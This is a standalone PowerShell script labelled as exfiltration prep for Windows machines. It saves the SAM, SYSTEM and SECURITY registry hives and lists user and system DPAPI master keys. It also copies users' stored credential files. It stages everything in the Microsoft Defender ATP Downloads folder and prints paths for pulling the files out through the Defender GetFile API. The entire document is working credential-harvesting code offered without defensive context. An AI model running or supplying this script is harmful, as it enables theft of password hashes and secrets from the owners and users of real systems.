$ErrorActionPreference = "Continue"
Write-Output "=== GETFILE EXFILTRATION PREP ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

$outDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# 1. Save SAM+SYSTEM+SECURITY hives to Downloads for GetFile retrieval
Write-Output "`n[HIVE_SAVE]"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    $outPath = "$outDir\${hive}_exfil.hiv"
    try {
        $r = reg save "HKLM\$hive" $outPath /y 2>&1
        if (Test-Path $outPath) {
            $sz = (Get-Item $outPath).Length
            $bytes = [System.IO.File]::ReadAllBytes($outPath)
            $hdr = ($bytes[0..3] | ForEach-Object { '{0:X2}' -f $_ }) -join ''
            Write-Output "  $hive : SAVED $sz bytes (hdr=$hdr) at $outPath"
        } else {
            Write-Output "  $hive : FAILED ($r)"
        }
    } catch { Write-Output "  $hive : ERROR ($_)" }
}

# 2. Collect DPAPI master keys
Write-Output "`n[DPAPI_COLLECT]"
$dpapiOut = "$outDir\dpapi_keys.txt"
try {
    $dpapiInfo = @()
    $dpapiInfo += "=== DPAPI Master Keys ==="
    $dpapiInfo += "Collected: $(Get-Date)"

    # System DPAPI
    $sysDpapi = Get-ChildItem "C:\Windows\System32\Microsoft\Protect\S-1-5-18\*" -ErrorAction SilentlyContinue
    $dpapiInfo += "`nSystem keys ($($sysDpapi.Count)):"
    foreach ($dk in $sysDpapi) {
        $dpapiInfo += "  $($dk.FullName) ($($dk.Length)b)"
    }

    # User DPAPI
    $userDirs = Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Protect\" -Directory -ErrorAction SilentlyContinue
    foreach ($ud in $userDirs) {
        $sid = $ud.Name
        $keys = Get-ChildItem $ud.FullName -ErrorAction SilentlyContinue
        $user = ($ud.FullName -split "\\Users\\")[1].Split("\\")[0]
        $dpapiInfo += "`nUser: $user SID: $sid (keys=$($keys.Count))"
        foreach ($k in $keys) {
            $dpapiInfo += "  $($k.Name) ($($k.Length)b)"
        }
    }

    $dpapiInfo -join "`n" | Set-Content $dpapiOut -Force
    Write-Output "  DPAPI info saved to $dpapiOut ($((Get-Item $dpapiOut).Length)b)"
} catch { Write-Output "  ERROR: $_" }

# 3. Collect credential files
Write-Output "`n[CRED_FILES]"
try {
    $credFiles = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Credentials\*" -Recurse -ErrorAction SilentlyContinue
    Write-Output "  Credential files found: $($credFiles.Count)"
    foreach ($cf in $credFiles) {
        $user = ($cf.FullName -split "\\Users\\")[1].Split("\\")[0]
        Write-Output "  [$user] $($cf.Name) ($($cf.Length)b)"
        # Copy to Downloads for exfil
        $dest = "$outDir\cred_${user}_$($cf.Name)"
        try {
            Copy-Item $cf.FullName $dest -Force
            Write-Output "    -> Copied to $dest"
        } catch { Write-Output "    -> Copy failed: $_" }
    }
} catch { Write-Output "  ERROR: $_" }

# 4. List all files ready for GetFile exfiltration
Write-Output "`n[EXFIL_READY]"
$exfilFiles = Get-ChildItem $outDir -ErrorAction SilentlyContinue | Sort-Object Length -Descending
Write-Output "  Files in Downloads: $($exfilFiles.Count)"
foreach ($f in $exfilFiles) {
    Write-Output "  $($f.Name) | $($f.Length)b | $($f.LastWriteTime)"
}

# 5. Output exact paths for GetFile API calls
Write-Output "`n[GETFILE_PATHS]"
foreach ($f in $exfilFiles | Where-Object { $_.Name -match "(SAM|SYSTEM|SECURITY|dpapi|cred_)" }) {
    Write-Output "  GETFILE: $($f.FullName)"
}

Write-Output "`n=== DONE ==="
